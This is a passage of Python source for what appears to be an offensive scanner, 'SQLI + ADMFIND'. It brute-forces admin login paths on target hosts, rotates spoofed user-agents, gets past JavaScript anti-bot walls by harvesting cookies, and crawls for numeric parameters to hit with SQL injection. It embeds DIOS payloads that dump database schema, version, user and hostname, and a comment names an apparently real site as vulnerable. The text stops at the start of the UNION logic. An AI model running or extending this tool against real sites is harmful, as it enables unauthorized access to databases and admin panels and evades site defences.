import re
import sys
import time
import random
import threading
import argparse
import hashlib
import secrets
import signal
import os
import queue
from pathlib import Path
from threading import Thread, Lock
from urllib.parse import urljoin, urlparse, parse_qs, quote
from concurrent.futures import ThreadPoolExecutor, as_completed

import requests
import urllib3
from bs4 import BeautifulSoup, Comment
from colorama import init, Fore, Style
from termcolor import colored

init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============================================================
# KONSTANTA
# ============================================================
PROBER_VERSION = "1.3"
AUTHOR = "Trix Cyrus"
COPYRIGHT = "Copyright © 2024 Trixsec Org"

VERBOSE = False
MIN_THREADS = 1
MAX_THREADS = 200
WARN_THREADS = 50
DEFAULT_HOSTS = 5
DEFAULT_PATH_THREADS = 5
DEFAULT_RATE = 5.0
PROBE_TIMEOUT = 8.0
REQUEST_TIMEOUT = 5.0
TIMEOUT = 10                 # sqli: timeout per request
CRAWL_WORKERS = 15           # sqli: worker crawl per host
WILDCARD_THRESHOLD = 0.30
BLOCK_THRESHOLD = 20
LEN_TOLERANCE_MIN = 64
MAX_URLS_HOSTFILE = 10
MAX_URLS_ADMFILE = 20

DEFAULT_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

DEFAULT_HEADERS = {
    "User-Agent": DEFAULT_UA,
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9,id;q=0.8",
}

TITLE_RE = re.compile(r"<title[^>]*>(.*?)</title>", re.I | re.S)
PASSWORD_RE = re.compile(r"""<input[^>]+type\s*=\s*["']?password""", re.I)
USERFIELD_RE = re.compile(
    r"""<input[^>]+name\s*=\s*["']?(user|username|userid|login)""", re.I)
STRONG_TITLE = ("admin", "login", "log in", "sign in", "signin", "dashboard",
                "control panel", "cpanel", "console", "backend", "administrator")

SQL_ERRORS = [
    "SQL syntax", "mysql_fetch", "You have an error in your SQL",
    "Warning: mysql", "Unclosed quotation mark",
]
BLOCK_STATUSES = (403, 406, 407, 429, 451)

USER_SENTINEL_RE = re.compile(r"~([A-Za-z0-9_.\-]{1,32}@[A-Za-z0-9_.%:\-]{1,64})~")
DIOS_SENTINEL = "~zet~"

FORM_BLOCK_RE = re.compile(r"<form\b[^>]*?>(.*?)</form>", re.I | re.S)
FORM_TAG_RE = re.compile(r"<form\b[^>]*?>", re.I)
FORM_ACTION_RE = re.compile(r"""\baction\s*=\s*["']([^"']*)["']""", re.I)
FORM_METHOD_RE = re.compile(r"""\bmethod\s*=\s*["']?([a-zA-Z]+)""", re.I)
INPUT_TAG_RE = re.compile(r"<input\b[^>]*>", re.I)
INPUT_NAME_RE = re.compile(r"""\bname\s*=\s*["']?([^"'\s>]+)""", re.I)
INPUT_VALUE_RE = re.compile(r"""\bvalue\s*=\s*["']([^"']*)["']""", re.I)
INPUT_TYPE_RE = re.compile(r"""\btype\s*=\s*["']?([a-zA-Z]+)""", re.I)

SPINNER_FRAMES = ["|", "/", "-", "\\"]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:123.0) Gecko/20100101 Firefox/123.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPad; CPU OS 17_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-S908B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.3 Safari/605.1.15",
]

DIOS_PAYLOADS = [
    "concat(0x7e7a65747e,concat%0b(@c:=0x00,if((select%20count(*)%20from%20/*!50000information_schema*/.columns%20/*!50000where*/%20table_schema%20not%20like%200x696e666f726d6174696f6e5f736368656d61%20and%20@c:=concat%0b(@c,0x3c62723e,/*!50000table_name*/,0x2e,/*!50000column_name*/)),0x00,0x00),@c),0x7e7a65747e)",
    "concat_ws('<br>',0x7e7a65747e,database(),version(),user(),@@hostname,(select(group_concat('<br>',table_name,':',column_name))from(information_schema.columns)where(table_Schema=database())))",
]

# ============================================================
# THREAD-AWARE OUTPUT
# ============================================================
_tls = threading.local()
_print_lock = threading.Lock()

def _tag():
    return getattr(_tls, "tag", "")

def out(msg=""):
    t = _tag()
    with _print_lock:
        print(f"{t}{msg}" if t else msg, flush=True)


def log(tag, msg, color="green"):
    prefix = _tag()
    print(prefix + colored("[", "white") + colored(tag, color, attrs=["bold"])
          + colored("] " + msg, color, attrs=["bold"]))


# ============================================================
# STATUS (spinner ringan)
# ============================================================
class Status:
    PARALLEL = False

    def __init__(self, msg):
        self.msg = msg
        self.i = 0
        self.done = False
        if Status.PARALLEL:
            out(f"  [-] {msg}")
        else:
            with _print_lock:
                sys.stdout.write(f"{_tag()}  [-] {msg}")
                sys.stdout.flush()

    def tick(self):
        if Status.PARALLEL or self.done:
            return
        self.i = (self.i + 1) % len(SPINNER_FRAMES)
        with _print_lock:
            sys.stdout.write(f"\r{_tag()}  [{SPINNER_FRAMES[self.i]}] {self.msg}")
            sys.stdout.flush()

    def _emit(self, marker, extra="", extra_color=Fore.YELLOW):
        self.done = True
        body = f"{marker} {self.msg}"
        if extra:
            body += f"  {extra_color}{extra}{Style.RESET_ALL}"
        if Status.PARALLEL:
            out(f"  {body}")
        else:
            with _print_lock:
                sys.stdout.write(f"\r  {body}\n")
                sys.stdout.flush()

    def ok(self, extra=""):
        self._emit(f"{Fore.GREEN}[✓]{Style.RESET_ALL}", extra, Fore.WHITE)

    def fail(self, extra=""):
        self._emit(f"{Fore.RED}[✗]{Style.RESET_ALL}", extra, Fore.YELLOW)

    def warn(self, extra=""):
        self._emit(f"{Fore.YELLOW}[!]{Style.RESET_ALL}", extra, Fore.YELLOW)

def handle_interrupt(signal, frame):
    print(colored("\n[", "white") + colored("INFO", "green", attrs=["bold"]) + colored("] Scan interrupted by user. Exiting...", "red", attrs=["bold"]))
    sys.exit(0)


def check_internet_connection():
    """Cek konektivitas keluar; hanya peringatan, tidak memblokir scan."""
    try:
        requests.get("https://www.google.com", timeout=5)
        log("INFO", "Internet connection verified.", "green")
        return True
    except requests.RequestException:
        log("!", "Tidak bisa menjangkau google.com — lanjut tanpa cek internet.", "yellow")
        return False

def check_for_updates():
    try:
        response = requests.get(
            "https://raw.githubusercontent.com/TrixSec/AdminProber/main/VERSION",
            timeout=10,
        )
        response.raise_for_status()
        latest_version = response.text.strip()

        if PROBER_VERSION != latest_version:
            log("•", f"Versi terbaru tersedia: {latest_version} (lokal: {PROBER_VERSION}).", "yellow")
            log("•", "Perbarui manual dari repo upstream; auto-pull dihapus demi keamanan.", "yellow")
        else:
            log("•", f"Anda memakai versi terbaru: {latest_version}.", "green")
    except requests.RequestException as e:
        log("×", f"Gagal mengambil versi terbaru: {e}", "red")

def print_banner():
    print(colored("  ╔══════════════════════════════════════╗", "cyan"))
    print(colored("  ║        SQLI + ADMFIND v1.3           ║", "cyan"))
    print(colored("  ║   discovery panel + uji UNION        ║", "cyan"))
    print(colored("  ╚══════════════════════════════════════╝", "cyan"))
    print(colored(f"  Made by {AUTHOR}", "yellow"))
    print(colored(f"  {COPYRIGHT}", "yellow"))

def load_admin_paths(filepath="wordlist/admin_paths.txt"):
    """Load admin paths from a file."""
    if not Path(filepath).exists():
        raise FileNotFoundError(f"Admin paths file not found: {filepath}")
    with open(filepath, "r", encoding="utf-8-sig") as f:
        paths = [line.strip() for line in f if line.strip() and not line.strip().startswith("#")]
    if not paths:
        raise ValueError(f"Wordlist kosong: {filepath}")
    return paths

def make_session():
    """Session dengan header browser + verifikasi TLS dimatikan (E6)."""
    s = requests.Session()
    s.headers.update(DEFAULT_HEADERS)
    s.verify = False
    # FIX #2: cookie hasil lewat JS-wall (wssplashchk/CF) per-thread. Cookie ini
    # TERIKAT ke User-Agent yang menyelesaikan challenge, jadi UA harus dikunci
    # ke DEFAULT_UA; UA acak dari get_headers() membuat cookie ditolak -> wall lagi.
    wc = getattr(_tls, "wall_cookies", None)
    if wc:
        s.headers["User-Agent"] = DEFAULT_UA
        for name, value in wc.items():
            s.cookies.set(name, value)
    return s


def _netloc(host, port):
    h = f"[{host}]" if ":" in host else host
    return f"{h}:{port}" if port else h


def normalize_target(raw):
    """'host', 'host:8010', atau URL -> (host, port) atau None kalau invalid."""
    s = raw.strip()
    if not s:
        return None
    if "://" not in s:
        s = "https://" + s
    try:
        p = urlparse(s)
    except ValueError:
        return None
    if p.scheme.lower() not in ("http", "https"):
        return None
    if not p.hostname:
        return None
    if p.username or p.password:
        return None
    try:
        port = p.port
    except ValueError:
        return None
    if p.path not in ("", "/") or p.query or p.fragment:
        return None
    host = p.hostname.lower().rstrip(".")
    if not host:
        return None
    return (host, port)

def read_target_lines(list_path):
    """Baca file target. '-' berarti stdin. Mengembalikan list baris mentah."""
    if list_path == "-":
        return sys.stdin.read().splitlines()
    p = Path(list_path)
    if not p.exists():
        raise FileNotFoundError(f"File target tidak ditemukan: {list_path}")
    if not p.is_file():
        raise ValueError(f"Bukan file: {list_path}")
    return p.read_text(encoding="utf-8-sig").splitlines()


def collect_targets(cli_targets, list_path):
    """Gabung -t (boleh diulang) dan -tl. Kembalikan (targets, invalid)."""
    raw_entries = [(t, "<cli>") for t in cli_targets]

    if list_path:
        for line in read_target_lines(list_path):
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            raw_entries.append((s, list_path))

    seen = set()
    targets, invalid = [], []
    for raw, src in raw_entries:
        parsed = normalize_target(raw)
        if parsed is None:
            invalid.append((raw, src))
            continue
        if parsed in seen:
            continue
        seen.add(parsed)
        targets.append(parsed)
    return targets, invalid

class RateLimiter:
    """Token bucket global: maksimal `rate` request/detik untuk seluruh proses."""

    def __init__(self, rate):
        self.min_interval = (1.0 / rate) if rate and rate > 0 else 0.0
        self.lock = Lock()
        self.next_time = time.monotonic()

    def acquire(self):
        if self.min_interval <= 0:
            return
        with self.lock:
            now = time.monotonic()
            if self.next_time > now:
                time.sleep(self.next_time - now)
                now = time.monotonic()
            self.next_time = now + self.min_interval


# probe_scheme dihapus: resolve_base() dari sqli yang menentukan skema per host

def get_title(html):
    m = TITLE_RE.search(html)
    if m:
        return re.sub(r"\s+", " ", m.group(1)).strip().lower()
    return ""


def fingerprint(session, base_url, timeout=REQUEST_TIMEOUT):
    """Pelajari wujud 'tidak ditemukan' milik situs ini."""
    samples = []
    for _ in range(2):
        fake = f"/__nx_{secrets.token_hex(6)}__/"
        try:
            r = session.get(urljoin(base_url, fake), timeout=timeout,
                            allow_redirects=True)
        except requests.RequestException:
            return None
        body = r.text
        clean_text = re.sub(r"<(script|style)[^>]*?>.*?</\1>", "", body, flags=re.S | re.I)
        clean_text = re.sub(r"<[^>]+>", " ", clean_text)
        clean_text = re.sub(r"\s+", " ", clean_text).strip()

        samples.append({
            "status": r.status_code,
            "final": r.url.rstrip("/"),
            "len": len(body),
            "text_len": len(clean_text),
            "title": get_title(body),
            "hash": hashlib.sha256(body.encode("utf-8", "ignore")).hexdigest(),
            "wall": is_wall_page(body),          # FIX #2b: tandai baseline yang wall
        })

    a, b = samples
    return {
        "status": a["status"],
        "final": a["final"],
        "len": a["len"],
        "text_len": a["text_len"],
        "title": a["title"],
        "hash": a["hash"],
        "wall": a["wall"] or b["wall"],
        "catch_all": (a["hash"] == b["hash"]) or (
            a["title"] == b["title"] and abs(a["text_len"] - b["text_len"]) < 50
        ),
        "len_tolerance": max(LEN_TOLERANCE_MIN, int(a["len"] * 0.02)),
    }

def looks_like_panel(response, baseline):
    """Sinyal kuat 'ini benar-benar halaman login panel'."""
    headers_lower = {k.lower() for k in response.headers}

    if response.status_code == 401 and "www-authenticate" in headers_lower:
        return True, "401+WWW-Authenticate"

    # 1. Wajib punya input password (Sinyal paling kuat)
    if PASSWORD_RE.search(response.text):
        return True, "password-input"

    # 2. Judul halaman beda dengan baseline, dan punya kata kunci admin
    title = get_title(response.text)
    if baseline and title == baseline["title"]:
        return False, ""  # Judulnya sama dengan halaman error/parkir

    for word in STRONG_TITLE:
        if word in title:
            return True, f"title:{word}"

    # 3. Username-field HANYA dianggap valid jika ada password-input
    # (aturan 1 sudah menangani password-input, jadi username-field tanpa password diabaikan)
    
    return False, ""

def scan_path_worker(base_url, path_queue, results, lock, limiter, baseline, stats,
                     timeout=REQUEST_TIMEOUT):
    """Worker: ambil path dari queue sampai habis atau target memblokir kita."""
    session = make_session()
    blocked = 0
    try:
        while True:
            if stats["blocked"]:
                break
            try:
                path = path_queue.get_nowait()
            except queue.Empty:
                break

            url = urljoin(base_url, path)
            try:
                limiter.acquire()
                if VERBOSE:
                    log("DBG", f"Testing {url}", "white")
                response = session.get(url, timeout=timeout, allow_redirects=True)
                body = response.text
                digest = hashlib.sha256(body.encode("utf-8", "ignore")).hexdigest()

                with lock:
                    stats["total"] += 1
                    stats["hashes"][digest] = stats["hashes"].get(digest, 0) + 1

                # (1) redirect collapse: 302 -> root berarti path tidak ada
                if response.history and response.url.rstrip("/") == base_url.rstrip("/"):
                    with lock:
                        stats["redirect_root"] += 1
                    continue

                # FIX #2: halaman di balik JS-wall (wssplashchk/CF) JANGAN
                # dibuang sebagai wildcard. Semua path menjawab interstitial
                # yang sama, jadi filter baseline menghapus panel yang asli
                # (samkong /backend/, marinejob /admin/). Kumpulkan untuk
                # verifikasi berbasis browser setelah scan.
                if is_wall_page(body):
                    with lock:
                        stats.setdefault("wall_urls", []).append(url)
                    continue

                # (2) bandingkan dengan baseline
                if baseline:
                    if digest == baseline["hash"]:
                        with lock:
                            stats["wildcard"] += 1
                        continue
                    if (baseline["catch_all"]
                            and response.status_code == baseline["status"]
                            and abs(len(body) - baseline["len"]) <= baseline["len_tolerance"]):
                        with lock:
                            stats["wildcard"] += 1
                        continue

                # (3) status harus layak
                if response.status_code not in (200, 401):
                    with lock:
                        stats["weak"] += 1
                    continue

                # (4) sinyal kuat
                ok, reason = looks_like_panel(response, baseline)
                if not ok:
                    with lock:
                        stats["weak"] += 1
                    continue

                with lock:
                    results.append((url, response.status_code, reason))
                log("FOUND", f"Admin panel: {url} ({response.status_code}, {reason})", "green")

            except requests.exceptions.ConnectionError:
                blocked += 1
                with lock:
                    stats["errors"] += 1
                if blocked >= BLOCK_THRESHOLD:
                    with lock:
                        stats["blocked"] = True
                    log("×", f"Target menutup koneksi {blocked}x (444/WAF?). "
                             f"Target ini dihentikan.", "red")
                    break
            except requests.RequestException:
                with lock:
                    stats["errors"] += 1
    finally:
        session.close()

def scan_target(host, port, scheme, admin_paths, threads, limiter):
    """Scan satu host: baseline dulu, lalu N worker sekuensial (D1)."""
    base_url = f"{scheme}://{_netloc(host, port)}/"

    fp_session = make_session()
    try:
        baseline = fingerprint(fp_session, base_url)
    finally:
        fp_session.close()

    # FIX #2b: baseline yang ternyata interstitial JS-wall bukan baseline asli.
    # Panen cookie lewat browser lalu ukur ulang supaya filter wildcard memakai
    # halaman 404 yang sebenarnya (bukan wall yang identik untuk semua path).
    if baseline and baseline.get("wall"):
        log("!", "baseline = JS-wall — panen cookie via browser lalu ukur ulang", "yellow")
        cookies = browser_clear_wall(base_url)
        if cookies:
            wc = getattr(_tls, "wall_cookies", None) or {}
            wc.update(cookies)
            _tls.wall_cookies = wc
            fp_session = make_session()
            try:
                baseline = fingerprint(fp_session, base_url)
            finally:
                fp_session.close()

    # FIX #2b: host yang men-drop koneksi (rate-limit/WAF) sering pulih setelah
    # jeda. Satu retry supaya host tidak langsung dilaporkan "tidak ada panel".
    if baseline is None:
        time.sleep(random.uniform(3.0, 6.0))
        fp_session = make_session()
        try:
            baseline = fingerprint(fp_session, base_url)
        finally:
            fp_session.close()

    if baseline is None:
        log("!", "Baseline gagal (koneksi) — target kemungkinan men-drop kita. Lanjut tanpa baseline.", "yellow")
    elif baseline["catch_all"]:
        log("!", f"Baseline: dua path acak -> body identik ({baseline['len']} byte, "
                 f"status {baseline['status']}). Situs ini catch-all.", "yellow")

    path_queue = queue.Queue()
    for path in admin_paths:
        path_queue.put(path)

    results, lock = [], Lock()
    stats = {"total": 0, "wildcard": 0, "redirect_root": 0, "weak": 0,
             "errors": 0, "blocked": False, "hashes": {}, "wall_urls": []}

    workers = []
    for _ in range(threads):
        t = Thread(target=scan_path_worker,
                   args=(base_url, path_queue, results, lock, limiter, baseline, stats),
                   daemon=True)
        workers.append(t)
        t.start()
    for t in workers:
        t.join()

    results.sort()
    return base_url, results, stats, baseline

def classify_target(results, stats, baseline):
    """Tentukan status target. Mengembalikan (status, rasio_dominan)."""
    if stats["blocked"]:
        return "blocked", 0.0
    if not results and baseline and baseline["catch_all"]:
        return "catch-all", 0.0

    # hitung dominasi body, TAPI keluarkan hash baseline (404 standar situs)
    counts = dict(stats["hashes"])
    if baseline:
        counts.pop(baseline.get("hash"), None)
    denom = sum(counts.values())
    top = max(counts.values()) if counts else 0
    ratio = (top / denom) if denom else 0.0

    if denom >= 10 and ratio >= WILDCARD_THRESHOLD:
        return "catch-all", ratio
    return "ok", ratio


# ============================================================
# SQLI — helper HTTP
# ============================================================
def encode_payload(p):
    if re.search(r"%[0-9a-fA-F]{2}", p):
        return p
    return quote(p, safe="")


def get_headers():
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": random.choice([
            "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
        ]),
        "Accept-Language": random.choice([
            "en-US,en;q=0.9",
            "en-GB,en;q=0.9",
            "id-ID,id;q=0.9,en;q=0.8",
            "en-US,en;q=0.5",
        ]),
        "Accept-Encoding": "gzip, deflate",
        "Connection": "keep-alive",
    }


def _get_session():
    s = getattr(_tls, "session", None)
    if s is None:
        s = requests.Session()
        s.headers.update(get_headers())
        s.verify = False
        _tls.session = s
    # FIX #2: terapkan cookie wall per-thread ke session sqli yang sudah ada.
    # UA juga dikunci ke DEFAULT_UA (yang menyelesaikan challenge), kalau tidak
    # cookie wssplashchk ditolak dan request kembali menerima interstitial.
    wc = getattr(_tls, "wall_cookies", None)
    if wc:
        s.headers["User-Agent"] = DEFAULT_UA
        for name, value in wc.items():
            s.cookies.set(name, value)
    return s


def reset_session():
    s = getattr(_tls, "session", None)
    if s is not None:
        s.cookies.clear()


def fetch(url):
    lim = getattr(_tls, "limiter", None)
    if lim is not None:
        lim.acquire()
    try:
        return _get_session().get(url, timeout=TIMEOUT, allow_redirects=True)
    except Exception:
        return None


# ============================================================
# SQLI — ekstraksi teks
# ============================================================
def get_visible_numbers(html):
    soup = BeautifulSoup(html, "html.parser")
    for tag in soup(["script", "style", "noscript", "head", "title", "meta", "link"]):
        tag.decompose()
    for c in soup.find_all(string=lambda t: isinstance(t, Comment)):
        c.extract()
    text = soup.get_text(" ")
    return set(re.findall(r"(?<![a-zA-Z0-9_])(\d{1,6})(?![a-zA-Z0-9_])", text))


def visible_text(html):
    soup = BeautifulSoup(html, "html.parser")
    for tag in soup(["script", "style", "noscript", "head", "title", "meta", "link"]):
        tag.decompose()
    for c in soup.find_all(string=lambda t: isinstance(t, Comment)):
        c.extract()
    return soup.get_text(" ", strip=True)


def extract_data_from_html(html):
    soup = BeautifulSoup(html, "html.parser")
    for tag in soup(["script", "style", "noscript", "head", "title", "meta", "link"]):
        tag.decompose()
    for c in soup.find_all(string=lambda t: isinstance(t, Comment)):
        c.extract()
    text = soup.get_text("\n", strip=True)
    lines = [l.strip() for l in text.split("\n") if l.strip()]
    return "\n".join(lines)


def has_table_column(text):
    for m in re.finditer(r"\b[a-zA-Z0-9_]{1,64}\.[a-zA-Z0-9_]{1,64}\b", text):
        if re.search(r"[a-zA-Z_]", m.group(0)):
            return True
    return False


# ============================================================
# SQLI — baseline & deteksi blokir
# ============================================================
def signature(html):
    h = re.sub(r"<(script|style)[^>]*?>.*?</\1>", " ", html, flags=re.S | re.I)
    h = re.sub(r"<!--.*?-->", " ", h, flags=re.S)
    h = re.sub(r"\b[0-9a-fA-F]{16,}\b", " ", h)
    h = re.sub(r"\b[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}\b", " ", h)
    h = re.sub(r"\b\d{10,13}\b", " ", h)
    h = re.sub(r"\b\d{4}-\d{2}-\d{2}[T ]\d{2}:\d{2}(:\d{2})?\b", " ", h)
    h = re.sub(r"""value\s*=\s*["'][^"']{16,}["']""", " ", h, flags=re.I)
    h = re.sub(r"\s+", " ", h).strip()
    return h


def build_baseline(url):
    r1 = fetch(url)
    if r1 is None:
        return None
    r2 = fetch(url)
    sigs = {signature(r1.text)}
    if r2 is not None:
        sigs.add(signature(r2.text))
    return {
        "resp": r1,
        "sigs": sigs,
        "nums": get_visible_numbers(r1.text),
        "status": r1.status_code,
    }


def is_blocked(resp):
    if resp is None:
        return False
    if resp.status_code not in BLOCK_STATUSES:
        return False
    low = resp.text.lower()
    return not any(e.lower() in low for e in SQL_ERRORS)


def baseline_changed(baseline, mod):
    if baseline is None or mod is None:
        return False
    low = mod.text.lower()
    for err in SQL_ERRORS:
        if err.lower() in low:
            return True
    if is_blocked(mod):
        return False
    if mod.status_code != baseline["status"]:
        return True
    if len(mod.text.strip()) == 0:
        return True
    return signature(mod.text) not in baseline["sigs"]


# ============================================================
# SQLI — parameter & URL
# ============================================================
def is_numeric_param(url):
    parsed = urlparse(url)
    if not parsed.query:
        return False
    for _, values in parse_qs(parsed.query, keep_blank_values=True).items():
        for v in values:
            if re.fullmatch(r"-?\d+", v):
                return True
    return False


class Injection:
    def __init__(self, parsed, params, key, value, index=0):
        self.parsed = parsed
        self.params = params
        self.key = key
        self.value = value
        self.index = index
        self.base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

    def url(self, new_value):
        parts = []
        for k, vs in self.params.items():
            qk = quote(str(k), safe="")
            if k == self.key:
                for i, v in enumerate(vs):
                    if i == self.index:
                        parts.append(f"{qk}={new_value}")
                    else:
                        parts.append(f"{qk}={quote(str(v), safe='')}")
            else:
                for v in vs:
                    parts.append(f"{qk}={quote(str(v), safe='')}")
        return f"{self.base}?{'&'.join(parts)}"


def find_numeric_params(params):
    out_list = []
    for k, vs in params.items():
        for i, v in enumerate(vs):
            if re.fullmatch(r"-?\d+", v):
                out_list.append((k, v, i))
    return out_list


def sanitize_name(raw):
    s = raw.strip()
    if s.startswith(("http://", "https://")):
        s = urlparse(s).netloc
    else:
        s = s.split("/")[0].split("?")[0]
    s = s.replace(":", "_")
    if s.lower().startswith("www."):
        s = s[4:]
    return s or "target"


def resolve_base(raw):
    raw = raw.strip().rstrip("/")
    if not raw:
        return None
    if raw.startswith(("http://", "https://")):
        candidates = [raw]
    else:
        if raw.startswith("//"):
            raw = raw[2:]
        m = re.match(r"^([^/?#]+)(.*)$", raw)
        if not m:
            return None
        hostpart = m.group(1)
        rest = m.group(2) or ""
        bare = hostpart[4:] if hostpart.lower().startswith("www.") else hostpart
        candidates = [
            f"https://{bare}{rest}",
            f"https://www.{bare}{rest}",
            f"http://{bare}{rest}",
            f"http://www.{bare}{rest}",
        ]
    for attempt in range(2):
        for c in candidates:
            try:
                r = requests.get(c, headers=get_headers(), timeout=TIMEOUT,
                                 allow_redirects=True, verify=False)
            except Exception:
                continue
            ct = r.headers.get("Content-Type", "")
            if r.status_code < 400 and ("text/html" in ct or len(r.text or "") > 100):
                return r.url
        if attempt == 0:
            time.sleep(random.uniform(3.0, 6.0))    # FIX: 1 retry untuk host drop
    return None


# ============================================================
# SQLI — crawl
# ============================================================
def extract_form_links(html, base_url):
    urls = set()
    for block in FORM_BLOCK_RE.finditer(html):
        form_html = block.group(0)
        tag_m = FORM_TAG_RE.search(form_html)
        tag = tag_m.group(0) if tag_m else form_html
        method_m = FORM_METHOD_RE.search(tag)
        method = (method_m.group(1) if method_m else "get").lower()
        if method != "get":
            continue
        action_m = FORM_ACTION_RE.search(tag)
        action = action_m.group(1) if action_m else ""
        if action.startswith(("javascript:", "mailto:", "tel:")):
            continue
        form_url = urljoin(base_url, action) if action else base_url
        parts = []
        for inp in INPUT_TAG_RE.findall(form_html):
            name_m = INPUT_NAME_RE.search(inp)
            if not name_m:
                continue
            name = name_m.group(1)
            type_m = INPUT_TYPE_RE.search(inp)
            itype = (type_m.group(1) if type_m else "text").lower()
            if itype in ("submit", "button", "reset", "image", "file"):
                continue
            val_m = INPUT_VALUE_RE.search(inp)
            val = val_m.group(1) if val_m else ""
            parts.append(f"{quote(name, safe='')}={quote(val, safe='')}")
        if parts:
            sep = "&" if "?" in form_url else "?"
            urls.add(f"{form_url}{sep}{'&'.join(parts)}")
        else:
            urls.add(form_url)
    return urls


def extract_links_fast(html, base_url):
    raw_links = re.findall(r'href=["\'](.*?)["\']', html, re.IGNORECASE)
    links = set()
    for link in raw_links:
        if link.startswith('#') or link.startswith('javascript:') or link.startswith('mailto:'):
            continue
        full_url = urljoin(base_url, link)
        if any(full_url.lower().endswith(ext) for ext in
               ['.jpg', '.png', '.css', '.js', '.pdf', '.zip', '.ico']):
            continue
        links.add(full_url)
    links |= extract_form_links(html, base_url)
    return links


def fetch_page_fast(url):
    try:
        time.sleep(random.uniform(0.03, 0.07))
        r = _get_session().get(url, timeout=TIMEOUT, allow_redirects=True, verify=False)
        if r.status_code == 200 and "text/html" in r.headers.get("Content-Type", ""):
            return url, r.text
    except Exception:
        pass
    return url, None


def find_parameters(base, max_params=10):
    domain = urlparse(base).netloc
    seen = set([base])
    targets = []

    out(f"  {Fore.CYAN}[*]{Style.RESET_ALL} crawl cepet (maksimal {max_params} parameter)...")

    url, html = fetch_page_fast(base)
    # FIX #2d: kalau crawl menerima interstitial wall (bukan HTML asli), ambil
    # homepage lewat browser. Tanpa ini, ekstraksi link dari halaman wall
    # menghasilkan 0 parameter -> tahap SQLi dilewati pada host yang di-wall.
    if not html or is_wall_page(html):
        out(f"  {Fore.YELLOW}[!]{Style.RESET_ALL} crawl kena JS-wall, ambil homepage via browser...")
        bhtml = browser_fetch_html(base)
        if bhtml:
            html = bhtml
            url = base
            out(f"  {Fore.GREEN}[✓]{Style.RESET_ALL} homepage via browser ({len(bhtml)} byte)")
    if not html:
        return targets

    if "?" in url and is_numeric_param(url):
        targets.append(url)

    # FIX #3: BFS 2 level sungguhan. Sebelumnya hanya link langsung dari
    # homepage yang di-fetch; halaman parameter seperti `event.php?id=` yang
    # di-link dari SUBhalaman (bukan homepage) tidak pernah ditemukan ->
    # find_parameters kembali kosong -> SQLi di-skip meski target vuln
    # (lihat CONTOH/vuln/lga.hephzibahnice.com.ng.txt: event.php?id=).
    # Sekarang link level-1 ikut di-fetch untuk mencari parameter level-2.
    MAX_PAGES = 40
    frontier = [u for u in extract_links_fast(html, base)
                if urlparse(u).netloc == domain and u not in seen]
    for u in frontier:
        seen.add(u)
    # prioritaskan yang berpotensi punya parameter
    frontier.sort(key=lambda u: ('?' in u or '=' in u), reverse=True)

    fetched = 0
    executor = ThreadPoolExecutor(max_workers=CRAWL_WORKERS)
    try:
        while frontier and fetched < MAX_PAGES and len(targets) < max_params:
            batch, frontier = frontier[:CRAWL_WORKERS], frontier[CRAWL_WORKERS:]
            future_to_url = {executor.submit(fetch_page_fast, u): u for u in batch}
            for future in as_completed(future_to_url):
                fetched += 1
                if len(targets) >= max_params:
                    break
                url_res, html_res = future.result()
                if "?" in url_res and is_numeric_param(url_res):
                    if url_res not in targets:
                        targets.append(url_res)
                        continue
                if not html_res:
                    continue
                for nl in extract_links_fast(html_res, url_res):
                    if urlparse(nl).netloc != domain or nl in seen:
                        continue
                    seen.add(nl)
                    if "?" in nl and is_numeric_param(nl):
                        if nl not in targets:
                            targets.append(nl)
                    elif fetched + len(frontier) < MAX_PAGES:
                        frontier.append(nl)     # level-2: fetch nanti
    finally:
        executor.shutdown(wait=False, cancel_futures=True)

    return targets[:max_params]


# ============================================================
# SQLI — marker & UNION
# ============================================================
def pick_unique_marker(orig_nums, col_count, orig_raw=""):
    marker = 81111
